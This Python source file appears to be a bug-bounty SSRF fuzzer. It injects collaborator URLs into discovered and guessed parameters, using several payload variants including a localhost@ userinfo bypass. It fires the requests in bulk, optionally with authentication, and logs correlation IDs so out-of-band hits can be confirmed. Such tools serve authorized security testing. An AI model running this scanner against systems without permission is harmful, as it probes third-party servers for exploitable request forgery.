#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
SsrfOobFang v1.0 — Out-of-Band SSRF Fuzzer

Injects a user-controlled collaborator URL into every (URL, parameter) pair
discovered upstream (arjun_fang Tool 7 + Tool 1 parameterized URL list, or any
URL/param source supplied on the command line). Each injection is stamped with
a short correlation ID embedded as the leftmost label of the OOB hostname, so
a hit landing in the collaborator log can be mapped back to the exact (url,
param, payload) that produced it.

Confirmation is out of band: this tool fires the requests and writes a
mapping file. The user verifies hits via their collaborator console
(interactsh-client, Burp Collaborator, own DNS server). Records start at
confidence="likely" / oob_confirmed=false and are upgraded post-hoc by
correlating the mapping file with the collab log.

Usage:
    # From orchestrate.py outputs:
    python3 ssrf_oob_fang.py \
        --from-arjun  /path/to/07_arjun_findings.json \
        --from-urls   ~/bugbounty/output/example.com/live_param_urls.txt \
        -r https://abc123.oast.live \
        -o ssrf_findings.json

    # Standalone, raw URL list (with query strings):
    python3 ssrf_oob_fang.py --from-urls urls.txt -r https://collab.com -o out.json

    # With auth:
    python3 ssrf_oob_fang.py --from-arjun arjun.json -r https://c.com \
        -o out.json --session session.json
"""

import argparse
import hashlib
import json
import random
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from pathlib import Path
from threading import Lock
from typing import Optional
from urllib.parse import urlencode, urlparse, urlunparse, parse_qsl

import requests
from requests.adapters import HTTPAdapter

# Framework root on sys.path so we can import the shared session helper.
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
try:
    from session import add_session_arg, load_session_from_args  # type: ignore
except ImportError:
    def add_session_arg(p):  # type: ignore
        p.add_argument("--session", default=None, help=argparse.SUPPRESS)
    def load_session_from_args(_a):  # type: ignore
        return None

requests.packages.urllib3.disable_warnings(
    requests.packages.urllib3.exceptions.InsecureRequestWarning
)

# Known SSRF sink param names — injected first / always.
SSRF_SINK_PARAMS = {
    "url", "uri", "src", "dest", "destination", "path", "ref", "data", "domain",
    "feed", "host", "link", "page", "file", "resource", "share", "site",
    "image", "image_url", "img", "img_url", "avatar",
    "callback", "redirect", "redirect_url", "redirect_uri", "return", "return_url",
    "return_to", "next", "continue", "goto", "target",
    "webhook", "hook", "fetch", "proxy", "to", "from", "preview", "html",
    "document", "src_url", "web", "content", "request",
}

# Payload variants per (url, param). Each one is a small string template that
# takes the OOB host (with correlation ID already baked in) and produces the
# value to assign to the parameter.
def _payload_variants(oob_host: str) -> list[tuple[str, str]]:
    """Return list of (variant_name, value) tuples to inject."""
    return [
        ("plain",     f"http://{oob_host}/"),
        ("https",     f"https://{oob_host}/"),
        ("noscheme",  oob_host),                 # bare hostname (DNS-only probe)
        ("protorel",  f"//{oob_host}/"),
        ("userinfo",  f"http://localhost@{oob_host}/"),
    ]


# ---------------------------------------------------------------------------
# Correlation IDs
# ---------------------------------------------------------------------------
def correlation_id(url: str, param: str, variant: str, seed: str) -> str:
    """Short, DNS-safe hash unique per (url, param, variant). 8 hex chars is
    enough — namespace per run is small. Lowercase to stay within DNS rules."""
    src = f"{seed}|{url}|{param}|{variant}".encode("utf-8", "replace")
    return hashlib.sha1(src).hexdigest()[:8]


def oob_hostname(collab_host: str, cid: str) -> str:
    """Build <cid>.<collab_host> with no protocol."""
    return f"{cid}.{collab_host}"


# ---------------------------------------------------------------------------
# Input ingestion
# ---------------------------------------------------------------------------
def load_arjun(path: Path) -> list[tuple[str, str]]:
    """Return list of (url, param_name) from arjun_findings.json."""
    out: list[tuple[str, str]] = []
    try:
        data = json.loads(path.read_text(errors="replace"))
    except (FileNotFoundError, OSError, json.JSONDecodeError) as e:
        print(f"[!] Failed to load arjun findings from {path}: {e}", file=sys.stderr)
        return out
    if not isinstance(data, list):
        return out
    for entry in data:
        url = entry.get("url", "")
        # Only GET-discovered params can be tested as querystring; POST bodies
        # would need a separate code path. For v1, GET only.
        if entry.get("method", "GET").upper() != "GET":
            continue
        if not url:
            continue
        for p in entry.get("params", []) or []:
            if isinstance(p, str) and p:
                out.append((url, p))
    return out


def load_url_list(path: Path) -> list[tuple[str, str]]:
    """Return (url, param) for every existing query param on every URL in the
    file. URLs without a query string are skipped here — sink-only injection
    happens separately in expand_with_sinks()."""
    out: list[tuple[str, str]] = []
    try:
        lines = path.read_text(errors="replace").splitlines()
    except (FileNotFoundError, OSError) as e:
        print(f"[!] Failed to read URL file {path}: {e}", file=sys.stderr)
        return out
    for ln in lines:
        ln = ln.strip()
        if not ln or not ln.startswith(("http://", "https://")):
            continue
        try:
            parsed = urlparse(ln)
        except ValueError:
            continue
        if not parsed.query:
            continue
        for name, _val in parse_qsl(parsed.query, keep_blank_values=True):
            if name:
                out.append((ln, name))
    return out


def expand_with_sinks(urls: list[str], sinks: set[str]) -> list[tuple[str, str]]:
    """For every URL (regardless of query string), add a (url, sink_param) for
    each known SSRF sink so we attempt them even if the app never advertised
    them. URLs may or may not already carry a query string."""
    out: list[tuple[str, str]] = []
    for u in urls:
        for s in sinks:
            out.append((u, s))
    return out


def url_list_all(path: Path) -> list[str]:
    """Return all valid http(s) URLs from path (for sink injection)."""
    try:
        return [
            ln.strip() for ln in path.read_text(errors="replace").splitlines()
            if ln.strip().startswith(("http://", "https://"))
        ]
    except (FileNotFoundError, OSError):
        return []


# ---------------------------------------------------------------------------
# URL fuzzing
# ---------------------------------------------------------------------------
def inject_param(url: str, param: str, value: str) -> str:
    """Return url with param set to value (replacing any existing occurrence
    and adding the param if missing). Preserves other query parameters."""
    parsed = urlparse(url)
    existing = parse_qsl(parsed.query, keep_blank_values=True)
    new_q = [(k, v) for (k, v) in existing if k != param]
    new_q.append((param, value))
    return urlunparse((
        parsed.scheme, parsed.netloc, parsed.path, parsed.params,
        urlencode(new_q, doseq=True), parsed.fragment,
    ))


# ---------------------------------------------------------------------------
# Request execution
# ---------------------------------------------------------------------------
class RateLimiter:
    """Trivial token-bucket-ish per-host limiter. Not exact; good enough to
    stop spamming a single host."""
    def __init__(self, per_second: int) -> None:
        self.min_interval = 1.0 / per_second if per_second > 0 else 0.0
        self._last: dict[str, float] = {}
        self._lock = Lock()

    def wait(self, host: str) -> None:
        if self.min_interval == 0:
            return
        with self._lock:
            now = time.monotonic()
            last = self._last.get(host, 0.0)
            delay = (last + self.min_interval) - now
            if delay > 0:
                time.sleep(delay)
                self._last[host] = last + self.min_interval
            else:
                self._last[host] = now


def fire(session_obj, http_sess: requests.Session, url: str, timeout: int,
         limiter: RateLimiter, verbose: bool) -> tuple[Optional[int], str]:
    """Send a GET and return (status_code, error_str). status_code is None on
    request failure. We do NOT follow redirects (some apps redirect to a safe
    error page after firing the SSRF — we want the issuing host's response)."""
    host = urlparse(url).netloc.lower()
    limiter.wait(host)
    try:
        headers = session_obj.request_headers(url) if session_obj is not None else None
        r = http_sess.get(
            url, timeout=timeout, allow_redirects=False, verify=False,
            headers=headers,
        )
        return r.status_code, ""
    except requests.exceptions.RequestException as e:
        if verbose:
            print(f"    request error {type(e).__name__} on {url}", file=sys.stderr)
        return None, f"{type(e).__name__}: {e}"


# ---------------------------------------------------------------------------
# Main driver
# ---------------------------------------------------------------------------
def main() -> None:
    parser = argparse.ArgumentParser(
        prog="ssrf_oob_fang.py",
        description="Out-of-band SSRF fuzzer — injects a collaborator URL into "
                    "discovered parameters with per-attempt correlation IDs.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            "  python3 ssrf_oob_fang.py --from-arjun arjun.json -r https://collab.com -o out.json\n"
            "  python3 ssrf_oob_fang.py --from-urls live_param_urls.txt -r https://collab.com -o out.json\n"
            "\n"
            "Confirmation is OUT OF BAND. After the run, cross-reference the\n"
            "correlation IDs in <output>.map.json with hits in your collaborator\n"
            "console (interactsh-client, Burp Collaborator, own DNS log).\n"
        ),
    )
    parser.add_argument(
        "-r", "--collab-url",
        required=True, metavar="URL",
        help="Collaborator base URL (e.g. https://abc.oast.live). Only the host "
             "portion is used; correlation IDs are prepended as a leftmost label.",
    )
    parser.add_argument(
        "-o", "--output",
        default="ssrf_oob_findings.json", metavar="FILE",
        help="Output JSON file (default: ssrf_oob_findings.json). The mapping "
             "file with correlation_id -> (url, param, variant) is written next "
             "to it as <output>.map.json.",
    )
    parser.add_argument(
        "--from-arjun", default=None, metavar="PATH",
        help="Path to arjun_findings.json (Tool 7 output). Method=GET entries used.",
    )
    parser.add_argument(
        "--from-urls", default=None, metavar="PATH",
        help="Path to a text file of URLs (one per line, http/https). Existing "
             "query parameters on each URL become fuzz targets.",
    )
    parser.add_argument(
        "--sink-only", action="store_true",
        help="Skip blind fuzzing of arbitrary discovered params; only fuzz "
             "params whose names match the known SSRF sink list.",
    )
    parser.add_argument(
        "--no-sinks", action="store_true",
        help="Do NOT inject the known SSRF sink params onto URLs that don't "
             "already carry them. Default behaviour is to add them.",
    )
    parser.add_argument(
        "-t", "--threads",
        type=int, default=10,
        help="Concurrent HTTP requests (default: 10).",
    )
    parser.add_argument(
        "--rate-limit",
        type=int, default=20, metavar="N",
        help="Max requests per second per target host (default: 20).",
    )
    parser.add_argument(
        "--timeout", type=int, default=8,
        help="Per-request HTTP timeout seconds (default: 8).",
    )
    parser.add_argument(
        "--max-requests", type=int, default=5000, metavar="N",
        help="Cap total HTTP requests fired (default: 5000). Excess is reported "
             "and dropped. Prevents fuzz explosions on large param sets.",
    )
    parser.add_argument(
        "--variants", default="plain,https,protorel,userinfo",
        help="Comma-separated payload variants to use. "
             "Choices: plain, https, noscheme, protorel, userinfo. "
             "(default: plain,https,protorel,userinfo)",
    )
    parser.add_argument(
        "--seed", default=None,
        help="Optional string mixed into correlation IDs so re-runs against "
             "the same target produce different IDs (default: timestamp).",
    )
    parser.add_argument(
        "-v", "--verbose", action="store_true",
        help="Verbose stderr output.",
    )
    parser.add_argument(
        "--dry-run", action="store_true",
        help="Print the URLs that WOULD be fired plus the correlation map, "
             "but do not actually send any requests. Useful for smoke tests.",
    )
    add_session_arg(parser)
    args = parser.parse_args()

    if not args.from_arjun and not args.from_urls:
        parser.error("At least one of --from-arjun or --from-urls is required.")

    # Resolve collab host from --collab-url (strip scheme + path).
    collab_parsed = urlparse(args.collab_url if "://" in args.collab_url
                             else f"https://{args.collab_url}")
    collab_host = (collab_parsed.netloc or collab_parsed.path).strip("/").lower()
    if not collab_host:
        parser.error(f"--collab-url did not yield a usable host: {args.collab_url!r}")

    # Parse + validate variants.
    requested_variants = {v.strip() for v in args.variants.split(",") if v.strip()}
    known_variants = {"plain", "https", "noscheme", "protorel", "userinfo"}
    bad = requested_variants - known_variants
    if bad:
        parser.error(f"Unknown variant(s): {sorted(bad)}. Choose from {sorted(known_variants)}.")

    seed = args.seed or str(int(time.time()))
    session_obj = load_session_from_args(args)
    if session_obj is not None:
        print(f"[*] Authenticated scan enabled: {session_obj.summary()}")

    # ---- Build (url, param) target list ----
    pairs: list[tuple[str, str]] = []

    if args.from_arjun:
        arjun_pairs = load_arjun(Path(args.from_arjun))
        pairs.extend(arjun_pairs)
        print(f"[*] Loaded {len(arjun_pairs)} (url, param) from arjun.")

    raw_urls: list[str] = []
    if args.from_urls:
        url_pairs = load_url_list(Path(args.from_urls))
        pairs.extend(url_pairs)
        raw_urls = url_list_all(Path(args.from_urls))
        print(f"[*] Loaded {len(url_pairs)} (url, existing-param) from URL list.")

    if args.sink_only:
        before = len(pairs)
        pairs = [(u, p) for (u, p) in pairs if p.lower() in SSRF_SINK_PARAMS]
        print(f"[*] --sink-only: filtered {before} → {len(pairs)} (sink names only).")

    if not args.no_sinks and raw_urls:
        sink_pairs = expand_with_sinks(raw_urls, SSRF_SINK_PARAMS)
        pairs.extend(sink_pairs)
        print(f"[*] Added {len(sink_pairs)} (url, sink-param) injections from URL list.")

    # Dedup at the (url, param) level — same target shouldn't be tested twice.
    seen: set[tuple[str, str]] = set()
    dedup_pairs: list[tuple[str, str]] = []
    for u, p in pairs:
        k = (u, p)
        if k in seen:
            continue
        seen.add(k)
        dedup_pairs.append(k)

    if not dedup_pairs:
        print("[!] No (url, param) targets to fuzz. Provide --from-arjun and/or "
              "--from-urls with usable input.", file=sys.stderr)
        # Still write empty outputs so callers see deterministic files.
        Path(args.output).write_text(json.dumps([], indent=2), encoding="utf-8")
        Path(args.output + ".map.json").write_text(json.dumps({}, indent=2), encoding="utf-8")
        sys.exit(0)

    # ---- Build all injection attempts (url, param, variant, cid, fuzzed_url) ----
    attempts: list[dict] = []
    for url, param in dedup_pairs:
        for variant_name in sorted(requested_variants):
            cid = correlation_id(url, param, variant_name, seed)
            oob_host = oob_hostname(collab_host, cid)
            value_pair = next((v for v in _payload_variants(oob_host) if v[0] == variant_name), None)
            if value_pair is None:
                continue
            _, value = value_pair
            fuzzed = inject_param(url, param, value)
            attempts.append({
                "correlation_id": cid,
                "original_url":   url,
                "param":          param,
                "variant":        variant_name,
                "oob_host":       oob_host,
                "fuzzed_url":     fuzzed,
            })

    # Random-shuffle so we spread load across hosts instead of hammering one in
    # sequence. Deterministic given --seed.
    random.Random(seed).shuffle(attempts)

    if len(attempts) > args.max_requests:
        print(f"[!] {len(attempts)} attempts > --max-requests {args.max_requests}; "
              f"dropping {len(attempts) - args.max_requests} attempts.")
        attempts = attempts[: args.max_requests]

    # ---- Mapping file: correlation_id -> attempt metadata ----
    mapping = {a["correlation_id"]: {
        "original_url": a["original_url"], "param": a["param"],
        "variant": a["variant"], "oob_host": a["oob_host"],
        "fuzzed_url": a["fuzzed_url"],
    } for a in attempts}

    map_path = Path(args.output + ".map.json")
    map_path.write_text(json.dumps(mapping, indent=2), encoding="utf-8")
    print(f"[*] Correlation map written: {map_path}  ({len(mapping)} attempts)")

    if args.dry_run:
        print("[*] --dry-run: not firing requests. Sample attempts:")
        for a in attempts[:5]:
            print(f"      {a['variant']:9s} cid={a['correlation_id']}  {a['fuzzed_url']}")
        Path(args.output).write_text(json.dumps([], indent=2), encoding="utf-8")
        sys.exit(0)

    # ---- Fire ----
    print(f"[*] Firing {len(attempts)} GETs with {args.threads} workers, "
          f"{args.rate_limit} req/s/host, timeout {args.timeout}s.")
    limiter = RateLimiter(args.rate_limit)
    http_sess = requests.Session()
    http_sess.mount("http://", HTTPAdapter(pool_maxsize=args.threads * 2))
    http_sess.mount("https://", HTTPAdapter(pool_maxsize=args.threads * 2))

    findings: list[dict] = []
    findings_lock = Lock()
    completed = 0

    def _run_one(a: dict) -> dict:
        status, err = fire(session_obj, http_sess, a["fuzzed_url"],
                           args.timeout, limiter, args.verbose)
        rec = dict(a)
        rec["http_status"] = status
        rec["request_error"] = err
        rec["oob_confirmed"] = False  # set externally after collab review
        return rec

    with ThreadPoolExecutor(max_workers=args.threads) as ex:
        futures = {ex.submit(_run_one, a): a for a in attempts}
        for fut in as_completed(futures):
            completed += 1
            rec = fut.result()
            with findings_lock:
                findings.append(rec)
            if completed % 50 == 0 or completed == len(attempts):
                print(f"    {completed}/{len(attempts)} fired", end="\r", flush=True)

    print()  # newline after carriage-return progress

    Path(args.output).write_text(json.dumps(findings, indent=2), encoding="utf-8")
    print(f"[+] Wrote {len(findings)} attempt records to {args.output}")

    # Summary
    ok = sum(1 for f in findings if f["http_status"] is not None and f["http_status"] < 500)
    err = sum(1 for f in findings if f["request_error"])
    print(f"[+] {ok} responses received, {err} request errors.")
    print()
    print("NEXT STEP: open your collaborator log (interactsh-client / Burp / DNS) "
          "and search for hostnames matching '<cid>." + collab_host + "'.")
    print("Each hit corresponds to one entry in: " + str(map_path))


if __name__ == "__main__":
    main()
